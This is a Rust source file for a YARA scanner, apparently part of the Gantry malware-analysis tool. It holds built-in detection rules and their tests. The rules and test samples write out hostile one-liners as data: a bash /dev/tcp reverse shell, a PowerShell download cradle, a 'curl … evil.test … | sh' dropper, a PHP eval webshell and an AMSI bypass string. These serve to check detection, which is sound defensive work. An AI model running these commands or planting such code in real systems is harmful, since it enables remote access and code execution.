            let mut sec = SectionBuilder::new(format!("YARA Match: {}", hit.rule.name))
                .table(&rows)
                .classification(sig_meta.classification)
                .heuristic(SectionHeuristic {
                    signature_id: sig_meta.id,
                    ..section_heuristic(
                        "YARA-1",
                        "YARA Signature Match",
                        score,
                        &attack_refs,
                        sigs,
                        description,
                    )
                })
                .tag("file.rule.yara", sig_tag);

            let implant = meta_str(&hit.rule.meta, &["implant", "malware_family", "family"])
                .unwrap_or(&hit.rule.name);
            sec = sec.tag("attribution.implant", implant.to_string());

            out.add_section(sec);
        }

        if scan_outcome.truncated {
            let mut sigs = BTreeMap::new();
            sigs.insert(
                "yara_scan_truncated".to_string(),
                scan_outcome.truncation_reasons.len().max(1) as u32,
            );
            // Whatever was left out may be where the malware is, so this is not a finished scan.
            out.add_temp_data(
                crate::SCAN_INCOMPLETE_KEY,
                serde_json::json!(scan_outcome
                    .truncation_reasons
                    .first()
                    .map_or("a safety limit was reached", String::as_str)),
            );
            const SHOWN: usize = 20;
            let reasons = &scan_outcome.truncation_reasons;
            let mut body = reasons[..reasons.len().min(SHOWN)].join("\n");
            if reasons.len() > SHOWN {
                body.push_str(&format!("\n… and {} more", reasons.len() - SHOWN));
            }
            let warn_sec = SectionBuilder::new("YARA Scan Truncated (Safety Limit Reached)")
                .text(body)
                .heuristic(section_heuristic(
                    "YARA-2",
                    "YARA Scan Truncated / Safety Limit Reached",
                    0,
                    &[],
                    sigs,
                    "YARA scan reached a safety cap and did not evaluate all bytes/steps.",
                ))
                .tag("file.behavior", "yara_scan_truncated");
            out.add_section(warn_sec);
        }

        Ok(out.build())
    }
}

/// Original `Suspicious_PDF_JavaScript` body. It matched the bare 3-byte tokens `/JS` and
/// `/AA`, which occur by chance inside compressed image/font streams of large PDFs, so
/// benign documents scored 500. Kept so stored copies can be upgraded in place.
const PDF_JS_RULE_V1: &str = r#"
rule Suspicious_PDF_JavaScript : pdf javascript {
    meta:
        description = "PDF document with embedded JavaScript and automatic action trigger"
        author = "Gantry"
        score = 500
        mitre_attack = "T1204.002, T1059.007"
        implant = "PDF-ActiveContent"
    strings:
        $pdf = "%PDF-" ascii
        $js1 = "/JavaScript" ascii
        $js2 = "/JS" ascii
        $act1 = "/OpenAction" ascii
        $act2 = "/AA" ascii
        $act3 = "/Launch" ascii
    condition:
        $pdf and any of ($js*) and any of ($act*)
}
"#;

/// Second shipped body: required value syntax after each key, but only whitespace as a
/// separator, so PDF comments between tokens (valid syntax) evaded it.
const PDF_JS_RULE_V2: &str = r#"
rule Suspicious_PDF_JavaScript : pdf javascript {
    meta:
        description = "PDF document with embedded JavaScript and automatic action trigger"
        author = "Gantry"
        score = 500
        mitre_attack = "T1204.002, T1059.007"
        implant = "PDF-ActiveContent"
    strings:
        $pdf = "%PDF-" ascii
        $js1 = /\/S\s*\/JavaScript[\s\/>]/ ascii
        $js2 = /\/JS\s*(\(|<[0-9A-Fa-f\s]|[0-9]+\s+[0-9]+\s+R)/ ascii
        $act1 = /\/OpenAction\s*(\[|<<|[0-9]+\s+[0-9]+\s+R)/ ascii
        $act2 = /\/AA\s*(<<|[0-9]+\s+[0-9]+\s+R)/ ascii
        $act3 = /\/S\s*\/Launch[\s\/>]/ ascii
    condition:
        $pdf and any of ($js*) and any of ($act*)
}
"#;

/// Current body. Requires each key to be followed by the value syntax it takes in a real PDF object
/// (string, hex string, dictionary, array or indirect reference), not just the name bytes,
/// allowing PDF whitespace or `%` comments between tokens.
const PDF_JS_RULE_V3: &str = r#"
rule Suspicious_PDF_JavaScript : pdf javascript {
    meta:
        description = "PDF document with embedded JavaScript and automatic action trigger"
        author = "Gantry"
        score = 500
        mitre_attack = "T1204.002, T1059.007"
        implant = "PDF-ActiveContent"
    strings:
        $pdf = "%PDF-" ascii
        $js1 = /\/S(\s|%[^\r\n]*[\r\n])*\/JavaScript[\s\/>%]/ ascii
        $js2 = /\/JS(\s|%[^\r\n]*[\r\n])*(\(|<[0-9A-Fa-f\s]|[0-9]+(\s|%[^\r\n]*[\r\n])+[0-9]+(\s|%[^\r\n]*[\r\n])+R)/ ascii
        $act1 = /\/OpenAction(\s|%[^\r\n]*[\r\n])*(\[|<<|[0-9]+(\s|%[^\r\n]*[\r\n])+[0-9]+(\s|%[^\r\n]*[\r\n])+R)/ ascii
        $act2 = /\/AA(\s|%[^\r\n]*[\r\n])*(<<|[0-9]+(\s|%[^\r\n]*[\r\n])+[0-9]+(\s|%[^\r\n]*[\r\n])+R)/ ascii
        $act3 = /\/S(\s|%[^\r\n]*[\r\n])*\/Launch[\s\/>%]/ ascii
    condition:
        $pdf and any of ($js*) and any of ($act*)
}
"#;

/// Took any program with the name of the function for one that patches it. Many parts of Windows
/// have it, because they write events or have scripts scanned.
const AMSI_RULE_V1: &str = r#"
rule Windows_AMSI_ETW_Bypass : evasion amsi {
    meta:
        description = "AMSI or ETW patching/bypass indicator"
        author = "Gantry"
        score = 750
        mitre_attack = "T1562.001"
        implant = "AMSI-Bypass"
    strings:
        $a1 = "AmsiScanBuffer" ascii wide
        $a2 = "amsiInitFailed" nocase ascii wide
        $a3 = "System.Management.Automation.AmsiUtils" nocase ascii wide
        $e1 = "EtwEventWrite" ascii wide
    condition:
        any of ($a*) or $e1
}
"#;

/// `(signature id, superseded rule body)` pairs. A stored built-in whose body still equals a
/// superseded version is replaced with the current body on startup; edited copies are kept.
pub fn superseded_builtin_signature_bodies() -> &'static [(&'static str, &'static str)] {
    &[
        ("gantry_pdf_js", PDF_JS_RULE_V1),
        ("gantry_pdf_js", PDF_JS_RULE_V2),
        ("gantry_amsi_etw_bypass", AMSI_RULE_V1),
    ]
}

fn builtin_signature_timestamp() -> DateTime<Utc> {
    static BUILTIN_TS: OnceLock<DateTime<Utc>> = OnceLock::new();
    *BUILTIN_TS.get_or_init(Utc::now)
}

fn make_builtin_sig(id: &str, name: &str, description: &str, data: &str) -> Signature {
    Signature {
        id: id.to_string(),
        signature_id: id.to_string(),
        name: name.to_string(),
        source: "gantry_builtin".to_string(),
        sig_type: "yara".to_string(),
        data: data.trim().to_string(),
        status: SignatureStatus::Deployed,
        classification: DEFAULT_CLASSIFICATION.to_string(),
        author: Some("Gantry Built-in Rules".to_string()),
        description: Some(description.to_string()),
        last_modified: builtin_signature_timestamp(),
        order: 1,
        stats: Stats::default(),
    }
}

/// 12 built-in high-signal YARA signatures shipped with Gantry.
pub fn default_signatures() -> Vec<Signature> {
    vec![
        make_builtin_sig(
            "gantry_eicar_test",
            "EICAR_Test_File",
            "Detects the standard 68-byte EICAR Anti-Virus Test File.",
            r#"
rule EICAR_Test_File : test eicar {
    meta:
        description = "Standard EICAR antivirus test string"
        author = "Gantry"
        score = 1000
        mitre_attack = "T1204"
        implant = "EICAR-Test-File"
    strings:
        $eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*" ascii
    condition:
        $eicar and filesize < 1KB
}
"#,
        ),
        make_builtin_sig(
            "gantry_ps_download_cradle",
            "PowerShell_Download_Cradle",
            "Detects PowerShell in-memory download and execution cradles.",
            r#"
rule PowerShell_Download_Cradle : powershell downloader {
    meta:
        description = "PowerShell download cradle combining remote fetch with IEX/Invoke-Expression"
        author = "Gantry"
        score = 600
        mitre_attack = "T1059.001, T1105"
        implant = "PowerShell-Cradle"
    strings:
        $exec1 = "Invoke-Expression" nocase ascii wide
        $exec2 = "IEX" nocase ascii wide
        $dl1 = "DownloadString" nocase ascii wide
        $dl2 = "DownloadData" nocase ascii wide
        $dl3 = "Invoke-WebRequest" nocase ascii wide
        $dl4 = "Net.WebClient" nocase ascii wide
        $enc = "-EncodedCommand" nocase ascii wide
    condition:
        (any of ($exec*) and any of ($dl*)) or ($enc and any of ($dl*))
}
"#,
        ),
        make_builtin_sig(
            "gantry_reverse_shell",
            "Reverse_Shell_Patterns",
            "Detects common Bash, Netcat, Python, and PowerShell reverse shell commands.",
            r#"
rule Reverse_Shell_Patterns : shell c2 {
    meta:
        description = "Common interactive reverse shell one-liners and socket redirects"
        author = "Gantry"
        score = 750
        mitre_attack = "T1059.004, T1071"
        implant = "ReverseShell"
    strings:
        $bash_tcp = "/dev/tcp/" ascii
        $bash_i = "bash -i" ascii
        $nc_e = /nc(at)?\s+-[a-zA-Z]*e\s+\/bin\/(ba)?sh/ ascii
        $py_sock = "socket.connect" ascii
        $py_dup = "os.dup2" ascii
        $ps_tcp = "System.Net.Sockets.TCPClient" nocase ascii wide
    condition:
        ($bash_tcp and $bash_i) or $nc_e or ($py_sock and $py_dup) or $ps_tcp
}
"#,
        ),
        make_builtin_sig(
            "gantry_pe_injection",
            "Suspicious_PE_Injection_Strings",
            "Detects Windows PE binaries referencing classic process injection APIs.",
            r#"
rule Suspicious_PE_Injection_Strings : pe injection {
    meta:
        description = "Windows executable containing process injection API cluster"
        author = "Gantry"
        score = 700
        mitre_attack = "T1055"
        implant = "PE-ProcessInjector"
    strings:
        $mz = { 4D 5A }
        $a1 = "VirtualAllocEx" ascii
        $a2 = "WriteProcessMemory" ascii
        $a3 = "CreateRemoteThread" ascii
        $a4 = "NtUnmapViewOfSection" ascii
        $a5 = "QueueUserAPC" ascii
    condition:
        $mz and 2 of ($a*)
}
"#,
        ),
        make_builtin_sig(
            "gantry_office_macro_autoopen",
            "Office_Macro_AutoOpen",
            "Detects Office documents with AutoOpen/Document_Open macro execution triggers.",
            r#"
rule Office_Macro_AutoOpen : office macro {
    meta:
        description = "Office VBA macro with auto-execution trigger and shell invocation"
        author = "Gantry"
        score = 650
        mitre_attack = "T1566.001, T1059.005"
        implant = "Office-Macro-Dropper"
    strings:
        $auto1 = "AutoOpen" nocase ascii wide
        $auto2 = "Document_Open" nocase ascii wide
        $auto3 = "Workbook_Open" nocase ascii wide
        $auto4 = "Auto_Open" nocase ascii wide
        $exec1 = "WScript.Shell" nocase ascii wide
        $exec2 = "CreateObject" nocase ascii wide
        $exec3 = "Shell(" nocase ascii wide
        $exec4 = "powershell" nocase ascii wide
    condition:
        any of ($auto*) and any of ($exec*)
}
"#,
        ),
        make_builtin_sig(
            "gantry_webshell",
            "Webshell_PHP_ASP_JSP",
            "Detects PHP, ASP, and JSP web shells executing request parameters.",
            r#"
rule Webshell_PHP_ASP_JSP : webshell {
    meta:
        description = "Server-side PHP/ASP/JSP webshell command execution pattern"
        author = "Gantry"
        score = 800
        mitre_attack = "T1059, T1190"
        implant = "WebShell"
    strings:
        $php_tag = "<?php" nocase ascii
        $php_exec = /(eval|assert|system|shell_exec|passthru)\s*\(\s*\$_(POST|GET|REQUEST|COOKIE)/ nocase ascii
        $jsp_exec = "Runtime.getRuntime().exec(" ascii
        $asp_exec = /eval\s*\(\s*Request\.(Item|Form|QueryString)/ nocase ascii
    condition:
        ($php_tag and $php_exec) or $jsp_exec or $asp_exec
}
"#,
        ),
        make_builtin_sig(
            "gantry_cred_dumper",
            "Credential_Dumper_Mimikatz_LSASS",
            "Detects Mimikatz and LSASS memory credential dumping indicators.",
            r#"
rule Credential_Dumper_Mimikatz_LSASS : credential_access {
    meta:
        description = "Mimikatz or LSASS memory credential dumper indicators"
        author = "Gantry"
        score = 900
        mitre_attack = "T1003.001"
        implant = "Mimikatz"
    strings:
        $m1 = "sekurlsa::logonpasswords" nocase ascii wide
        $m2 = "lsadump::sam" nocase ascii wide
        $m3 = "gentilkiwi" nocase ascii wide
        $m4 = "mimikatz" nocase ascii wide
        $dump = "MiniDumpWriteDump" ascii wide
        $lsass = "lsass.exe" nocase ascii wide
    condition:
        any of ($m*) or ($dump and $lsass)
}
"#,
        ),
        make_builtin_sig(
            "gantry_ransomware_note",
            "Ransomware_Note_Indicators",
            "Detects ransomware ransom demand notes referencing file encryption and crypto payment.",
            r#"
rule Ransomware_Note_Indicators : ransomware {
    meta:
        description = "Ransomware demand note indicating encrypted files and ransom payment instructions"
        author = "Gantry"
        score = 850
        mitre_attack = "T1486"
        implant = "Ransomware-Note"
    strings:
        $enc1 = "your files have been encrypted" nocase ascii wide
        $enc2 = "all your files are encrypted" nocase ascii wide
        $enc3 = "decrypt your files" nocase ascii wide
        $pay1 = "bitcoin" nocase ascii wide
        $pay2 = "tor browser" nocase ascii wide
        $pay3 = ".onion" nocase ascii wide
        $pay4 = "ransom" nocase ascii wide
    condition:
        any of ($enc*) and any of ($pay*)
}
"#,
        ),
        make_builtin_sig(
            "gantry_pdf_js",
            "Suspicious_PDF_JavaScript",
            "Detects PDF files combining embedded JavaScript with automatic execution triggers.",
            PDF_JS_RULE_V3,
        ),
        make_builtin_sig(
            "gantry_encoded_bash_dropper",
            "Encoded_Bash_Dropper",
            "Detects encoded Bash droppers decoding Base64 or curling remote scripts into a shell.",
            r#"
rule Encoded_Bash_Dropper : linux dropper {
    meta:
        description = "Shell dropper piping remote download or base64-decoded payload into sh/bash"
        author = "Gantry"
        score = 600
        mitre_attack = "T1059.004, T1027"
        implant = "Bash-Dropper"
    strings:
        $b64_pipe = /base64\s+(-d|--decode)\s*\|\s*(ba)?sh/ ascii
        $curl_pipe = /(curl|wget)\s+[^\n|]{4,120}\|\s*(ba)?sh/ ascii
    condition:
        any of them
}
"#,
        ),
        make_builtin_sig(
            "gantry_html_smuggling",
            "HTML_Smuggling_Dropper",
            "Detects HTML smuggling scripts assembling binary blobs client-side.",
            r#"
rule HTML_Smuggling_Dropper : html smuggling {
    meta:
        description = "HTML smuggling combining atob() decoding with Blob/URL.createObjectURL delivery"
        author = "Gantry"
        score = 550
        mitre_attack = "T1027.006"
        implant = "HTML-Smuggler"
    strings:
        $atob = "atob(" ascii
        $blob = "new Blob(" ascii
        $u8 = "Uint8Array" ascii
        $url = "createObjectURL" ascii
    condition:
        $atob and ($blob or $u8) and $url
}
"#,
        ),
        make_builtin_sig(
            "gantry_amsi_etw_bypass",
            "Windows_AMSI_ETW_Bypass",
            "Detects PowerShell or binary AMSI/ETW defense evasion bypasses.",
            r#"
rule Windows_AMSI_ETW_Bypass : evasion amsi {
    meta:
        description = "AMSI or ETW patching/bypass indicator"
        author = "Gantry"
        score = 750
        mitre_attack = "T1562.001"
        implant = "AMSI-Bypass"
    strings:
        $a1 = "AmsiScanBuffer" ascii wide
        $a2 = "amsiInitFailed" nocase ascii wide
        $a3 = "System.Management.Automation.AmsiUtils" nocase ascii wide
        $e1 = "EtwEventWrite" ascii wide
        $program = { 4D 5A }
        $change1 = "VirtualProtect" nocase ascii wide
        $change2 = "NtProtectVirtualMemory" nocase ascii wide
        $change3 = "WriteProcessMemory" nocase ascii wide
        $uses_amsi = "AmsiInitialize" ascii wide
        $uses_etw = "EventRegister" ascii wide
    condition:
        $a3
        or (not $program at 0 and ($a1 or $a2 or $e1))
        or ($program at 0 and any of ($change*)
            and (($a1 and not $uses_amsi) or ($e1 and not $uses_etw)))
}
"#,
        ),
    ]
}

#[cfg(test)]
mod tests {
    use std::sync::{Arc, RwLock};

    use chrono::Duration;
    use gantry_identify::identify_bytes_with_name;
    use gantry_models::FileInfo;

    use super::*;
    use crate::sdk::{
        DefaultSignatureProvider, NoopListLookup, SignatureProvider, StaticSignatureProvider,
    };

    struct MutableSignatureProvider {
        signatures: RwLock<Vec<Signature>>,
    }

    impl MutableSignatureProvider {
        fn new(signatures: Vec<Signature>) -> Self {
            Self {
                signatures: RwLock::new(signatures),
            }
        }

        fn set(&self, signatures: Vec<Signature>) {
            *self.signatures.write().unwrap() = signatures;
        }
    }

    impl SignatureProvider for MutableSignatureProvider {
        fn deployed_signatures(&self) -> Vec<Signature> {
            self.signatures.read().unwrap().clone()
        }
    }

    fn make_test_request(
        file_name: &str,
        bytes: Vec<u8>,
        signatures: Arc<dyn SignatureProvider>,
    ) -> ServiceRequest {
        let ident = identify_bytes_with_name(&bytes, Some(file_name));
        let now = Utc::now();
        let file_info = FileInfo {
            sha256: ident.sha256.clone(),
            sha1: ident.sha1,
            md5: ident.md5,
            ssdeep: ident.ssdeep,
            tlsh: None,
            size: ident.size,
            file_type: ident.file_type,
            mime: Some(ident.mime),
            magic: ident.magic,
            entropy: ident.entropy,
            ascii: ident.ascii,
            hex: ident.hex,
            seen_first: now,
            seen_last: now,
            seen_count: 1,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            expiry_ts: None,
            is_section_image: false,
            is_supplementary: false,
            labels: Vec::new(),
            uri_info: None,
        };
        ServiceRequest {
            sid: "test-sid".to_string(),
            sha256: ident.sha256,
            file_name: file_name.to_string(),
            file_bytes: Arc::new(bytes),
            file_info,
            depth: 0,
            max_depth: 5,
            deep_scan: false,
            service_params: BTreeMap::new(),
            temp_data: BTreeMap::new(),
            lists: Arc::new(NoopListLookup),
            signatures,
        }
    }

    fn make_custom_sig(id: &str, name: &str, data: &str) -> Signature {
        Signature {
            id: id.to_string(),
            signature_id: id.to_string(),
            name: name.to_string(),
            source: "unit_test".to_string(),
            sig_type: "yara".to_string(),
            data: data.trim().to_string(),
            status: SignatureStatus::Deployed,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            author: None,
            description: None,
            last_modified: Utc::now(),
            order: 1,
            stats: Stats::default(),
        }
    }

    #[tokio::test]
    async fn ruleset_cache_compiles_once_for_unchanged_signatures_and_invalidates_on_change() {
        let svc = YaraScannerService::new();
        assert_eq!(svc.compile_count(), 0);

        let sig1 = make_custom_sig(
            "sig_1",
            "Alpha_Rule",
            r#"
rule Alpha_Rule {
    strings:
        $a = "ALPHA_MARKER" nocase ascii wide
    condition:
        $a
}
"#,
        );
        let provider = Arc::new(MutableSignatureProvider::new(vec![sig1.clone()]));

        // Scan file #1 -> compiles ruleset once
        let req1 = make_test_request(
            "file1.txt",
            b"contains alpha_marker here".to_vec(),
            provider.clone(),
        );
        let out1 = svc.execute(&req1).await.unwrap();
        assert_eq!(out1.sections.len(), 1);
        assert_eq!(svc.compile_count(), 1);

        // Scan file #2 (different content, unchanged signatures) -> cache hit, STILL compile_count == 1
        let req2 = make_test_request(
            "file2.txt",
            b"completely benign payload".to_vec(),
            provider.clone(),
        );
        let out2 = svc.execute(&req2).await.unwrap();
        assert!(out2.sections.is_empty());
        assert_eq!(svc.compile_count(), 1);

        // Add a second deployed signature -> cache invalidated -> compile_count == 2
        let sig2 = make_custom_sig(
            "sig_2",
            "Beta_Rule",
            r#"
rule Beta_Rule {
    strings:
        $b = "BETA_MARKER" ascii
    condition:
        $b
}
"#,
        );
        provider.set(vec![sig1.clone(), sig2.clone()]);

        let req3 = make_test_request(
            "file3.txt",
            b"trigger BETA_MARKER now".to_vec(),
            provider.clone(),
        );
        let out3 = svc.execute(&req3).await.unwrap();
        assert_eq!(out3.sections.len(), 1);
        assert!(out3.sections[0].title_text.contains("Beta_Rule"));
        assert_eq!(svc.compile_count(), 2);

        // Modify an existing signature's rule data -> cache invalidated -> compile_count == 3
        let mut sig2_modified = sig2.clone();
        sig2_modified.data = r#"
rule Beta_Rule {
    strings:
        $b = "GAMMA_MARKER" ascii
    condition:
        $b
}
"#
        .to_string();
        sig2_modified.last_modified += Duration::seconds(1);
        provider.set(vec![sig1.clone(), sig2_modified]);

        let req4 = make_test_request(
            "file4.txt",
            b"trigger GAMMA_MARKER now".to_vec(),
            provider.clone(),
        );
        let out4 = svc.execute(&req4).await.unwrap();
        assert_eq!(out4.sections.len(), 1);
        assert_eq!(svc.compile_count(), 3);

        // Scanning again with unchanged modified signatures -> cache hit -> STILL 3
        let req5 = make_test_request("file5.txt", b"old BETA_MARKER".to_vec(), provider.clone());
        let out5 = svc.execute(&req5).await.unwrap();
        assert!(out5.sections.is_empty());
        assert_eq!(svc.compile_count(), 3);
    }

    #[tokio::test]
    async fn default_signature_provider_reuses_compiled_ruleset_across_files() {
        let svc = YaraScannerService::new();
        let prov: Arc<dyn SignatureProvider> = Arc::new(DefaultSignatureProvider);

        let r1 = make_test_request(
            "benign1.txt",
            b"normal document content".to_vec(),
            prov.clone(),
        );
        let r2 = make_test_request(
            "eicar.com",
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*".to_vec(),
            prov.clone(),
        );
        let r3 = make_test_request(
            "cradle.ps1",
            b"IEX (New-Object Net.WebClient).DownloadString('http://x.test/p')".to_vec(),
            prov.clone(),
        );

        assert!(svc.execute(&r1).await.unwrap().sections.is_empty());
        assert!(!svc.execute(&r2).await.unwrap().sections.is_empty());
        assert!(!svc.execute(&r3).await.unwrap().sections.is_empty());
        assert_eq!(
            svc.compile_count(),
            1,
            "DefaultSignatureProvider should reuse the compiled ruleset across all files"
        );
    }

    #[test]
    fn modifiers_overlaps_hex_and_regex() {
        let rule_src = r#"
rule Case_Sensitive_And_Nocase_And_Fullword {
    strings:
        $exact = "Test" ascii
        $nc_fw = "test" nocase fullword ascii
        $up_fw = "TEST" fullword ascii
        $wide_only = "Beacon" wide nocase
        $both_aw = "DualHit" ascii wide nocase
        $wide_fw = "Word" wide fullword
    condition:
        any of them
}

rule Overlapping_And_Shared_Literals {
    strings:
        $aa = "aa" ascii
        $foo = "foo" ascii
        $foobar = "foobar" ascii
        $ooba = "ooba" ascii
        $shared = "test" nocase ascii
    condition:
        #aa == 3 and $foo and $foobar and $ooba and @foobar == @foo and $shared
}

rule Hex_Pure_Wildcard_Masked_And_Jump {
    strings:
        $mz = { 4D 5A }
        $wild = { DE ?? 4? ?F [1-3] EE }
    condition:
        $mz and $wild
}

rule Regex_Ascii_And_Wide {
    strings:
        $re_a = /cmd\.exe\s+\/c\s+\w+/i
        $re_w = /powershell\s+-enc/i wide
    condition:
        $re_a and $re_w
}
"#;
        let rules = parse_yara_rules(rule_src).unwrap();
        let compiled = CompiledYaraRuleset::compile(rules.clone());
        assert_eq!(compiled.rule_count(), 4);
        assert_eq!(compiled.regex_count(), 2);
        // "Test", "test", "TEST", "test" share a single lowercased Aho-Corasick pattern!
        assert!(compiled.literal_pattern_count() > 0);

        let mut payload = Vec::new();
        payload.extend_from_slice(&[0x4D, 0x5A, 0x90, 0x00]);
        payload.extend_from_slice(b" myTest test TEST aaaa foobar ");
        // Wide "beacon"
        for &b in b"bEaCoN" {
            payload.push(b);
            payload.push(0x00);
        }
        payload.extend_from_slice(b" ");
        // Wide "DualHit" before ASCII "dualhit" to test ascii-first ordering & @offset
        for &b in b"DUALHIT" {
            payload.push(b);
            payload.push(0x00);
        }
        payload.extend_from_slice(b" dualhit ");
        // Fullword wide: "xWord" (should fail left word check) vs " Word " (should pass)
        for &b in b"xWord" {
            payload.push(b);
            payload.push(0x00);
        }
        payload.push(b' ');
        for &b in b"Word" {
            payload.push(b);
            payload.push(0x00);
        }
        payload.push(b' ');
        payload.push(0x00);
        // Hex wildcard + masked + jump: DE 77 49 2F <2 bytes> EE
        payload.extend_from_slice(&[0xDE, 0x77, 0x49, 0x2F, 0x11, 0x22, 0xEE]);
        payload.extend_from_slice(b" CMD.EXE /c whoami ");
        // Ensure 2-byte alignment for UTF-16LE wide regex payload
        if payload.len() % 2 != 0 {
            payload.push(b' ');
        }
        // Wide regex payload
        for &b in b"PowerShell -enc" {
            payload.push(b);
            payload.push(0x00);
        }

        let hits = compiled.scan(&payload);
        assert_eq!(hits.len(), 4);

        // Verify fullword rejected "myTest" and "xWord" specifically
        let r0 = &hits[0];
        assert_eq!(r0.rule.name, "Case_Sensitive_And_Nocase_And_Fullword");
        let exact_hits: Vec<_> = r0.matches.iter().filter(|m| m.id == "$exact").collect();
        let nc_fw_hits: Vec<_> = r0.matches.iter().filter(|m| m.id == "$nc_fw").collect();
        let up_fw_hits: Vec<_> = r0.matches.iter().filter(|m| m.id == "$up_fw").collect();
        let wide_fw_hits: Vec<_> = r0.matches.iter().filter(|m| m.id == "$wide_fw").collect();
        assert_eq!(exact_hits.len(), 1);
        assert_eq!(nc_fw_hits.len(), 2); // "test" and "TEST", NOT "myTest"
        assert_eq!(up_fw_hits.len(), 1); // only "TEST"
        assert_eq!(wide_fw_hits.len(), 1); // only " Word ", NOT "xWord"
    }

    #[test]
    fn each_built_in_rule_finds_what_it_is_for() {
        let mut inject = vec![0x4D, 0x5A, 0x90, 0x00];
        inject.extend_from_slice(b"VirtualAllocEx\0WriteProcessMemory\0CreateRemoteThread");
        let mimikatz: Vec<u8> = b"Sekurlsa::LogonPasswords"
            .iter()
            .flat_map(|b| [*b, 0])
            .collect();
        let samples: Vec<&[u8]> = vec![
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
            b"IEX (New-Object Net.WebClient).DownloadString('http://x.test/p')",
            b"bash -i >& /dev/tcp/198.51.100.1/4444 0>&1",
            &inject,
            b"Sub AutoOpen()\nCreateObject(\"WScript.Shell\").Run \"powershell\"\nEnd Sub",
            b"<?php eval($_POST['cmd']); ?>",
            &mimikatz,
            b"ALL YOUR FILES ARE ENCRYPTED! Send Bitcoin via Tor Browser (.onion)",
            b"%PDF-1.7\n<< /OpenAction 1 0 R /S /JavaScript /JS (alert(1)) >>",
            b"echo YWJj | base64 -d | bash; curl -fsSL http://evil.test/s.sh | sh",
            b"<script>const b = new Blob([atob('AAAA')]); URL.createObjectURL(b);</script>",
            b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); EtwEventWrite",
        ];
        let signatures = default_signatures();
        assert_eq!(signatures.len(), 12);
        let ruleset = CompiledYaraRuleset::compile_signatures(&signatures);
        assert!(ruleset.unusable.is_empty(), "{:?}", ruleset.unusable);
        let mut unused: Vec<&str> = signatures.iter().map(|s| s.name.as_str()).collect();
        for sample in samples {
            for hit in ruleset.scan(sample) {
                unused.retain(|name| *name != hit.rule.name);
            }
        }
        assert!(unused.is_empty(), "nothing found by {unused:?}");
        assert!(ruleset.scan(b"Quarterly meeting notes").is_empty());
    }

    #[test]
    fn rules_that_count_or_place_matches_are_right_or_say_they_are_not() {
        let scan = |condition: &str, data: &[u8]| {
            let source = format!("rule r {{ strings: $a = \"x\" condition: {condition} }}");
            let ruleset = CompiledYaraRuleset::compile(parse_yara_rules(&source).unwrap());
            let outcome = ruleset.scan_with_meta_filtered(data, |_| true);
            (!outcome.hits.is_empty(), outcome.truncated)
        };
        let (found, clean, unsure) = ((true, false), (false, false), (false, true));
        let many = |n: usize| "x ".repeat(n).into_bytes();
        assert_eq!(scan("#a > 50", &many(51)), found);
        assert_eq!(scan("#a > 50", &many(50)), clean);
        assert_eq!(scan("#a == 75", &many(75)), found);
        assert_eq!(scan("#a == 3", &many(500)), clean);
        assert_eq!(scan("#a > 20000", &many(20_001)), unsure);
        assert_eq!(scan("#a == 10001", &many(10_001)), unsure);
        assert_eq!(scan("10001 == #a", &many(10_001)), unsure);
        assert_eq!(scan("#a == 10001", &many(9_000)), clean);
        assert_eq!(scan("#a == 3 and #a > 20000", &many(20_001)), clean);
        // Matches are kept from the start of the file, so an early position is certain.
        let late = [b"  ".to_vec(), many(500)].concat();
        assert_eq!(scan("$a at 0", &late), clean);
        assert_eq!(scan("$a at 2", &late), found);
        assert_eq!(scan("$a at 900", &late), found);
        assert_eq!(scan("$a at 901", &late), clean);
        let later = many(20_000);
        assert_eq!(scan("$a at 39000", &later), unsure);
        assert_eq!(scan("$a at 39000 and filesize < 10", &later), clean);
        assert_eq!(scan("$a at 39000 or filesize > 10", &later), found);
        assert_eq!(
            scan("for all i in (1..#a) : (@a[i] < 50000)", &later),
            unsure
        );
        assert_eq!(scan("for all i in (1..#a) : (@a[i] < 5)", &later), clean);
        assert_eq!(scan("for any i in (1..#a) : (@a[i] == 4)", &later), found);
    }

    #[tokio::test]
    async fn oversized_regex_respects_size_limit_without_panicking() {
        // Huge repetition count exceeds MAX_REGEX_SIZE_LIMIT (2 MiB)
        let sig = make_custom_sig(
            "huge_re",
            "Huge_Regex",
            r#"
rule Huge_Regex {
    strings:
        $re = /a{1000000}/
        $lit = "FINDME" ascii
    condition:
        $re or $lit
}
"#,
        );
        let svc = YaraScannerService::new();
        let prov = Arc::new(StaticSignatureProvider::new(vec![sig]));
        let req = make_test_request("sample.txt", b"hello FINDME world".to_vec(), prov);
        let out = svc.execute(&req).await.unwrap();
        assert!(out.sections[0].title_text.contains("Huge_Regex"));
        // The rest of the rule still works, but the scan must not pass for a complete one.
        let left_out = &out.temp_data_updates[crate::SCAN_INCOMPLETE_KEY];
        assert!(left_out.as_str().unwrap().contains("Huge_Regex"));
        assert_eq!(svc.compile_count(), 1);
        let rule = parse_yara_rules("rule r { strings: $x = /[/ condition: $x }").unwrap();
        assert!(check_rule(&rule[0]).is_err());
    }

    #[tokio::test]
    async fn yara_scanner_filters_tlp_red_rules_on_tlp_clear_submissions() {
        let mut red_sig = make_custom_sig(
            "red_secret_rule",
            "TopSecret_Implant",
            r#"
rule TopSecret_Implant {
    meta:
        score = 900
    strings:
        $s = "SECRET_MARKER" ascii
    condition:
        $s
}
"#,
        );
        red_sig.classification = "TLP:RED".to_string();

        let clear_sig = make_custom_sig(
            "clear_rule",
            "Clear_Rule",
            r#"
rule Clear_Rule {
    meta:
        score = 300
    strings:
        $s = "SECRET_MARKER" ascii
    condition:
        $s
}
"#,
        );

        let svc = YaraScannerService::new();
        let prov: Arc<dyn SignatureProvider> =
            Arc::new(StaticSignatureProvider::new(vec![red_sig, clear_sig]));

        // TLP:CLEAR submission MUST only evaluate Clear_Rule, never TopSecret_Implant
        let req_clear = make_test_request("clear.bin", b"SECRET_MARKER".to_vec(), prov.clone());
        let out_clear = svc.execute(&req_clear).await.unwrap();
        assert_eq!(out_clear.sections.len(), 1);
        assert!(out_clear.sections[0].title_text.contains("Clear_Rule"));
        assert_eq!(out_clear.total_score(), 300);

        // TLP:RED submission MAY evaluate both Clear_Rule and TopSecret_Implant
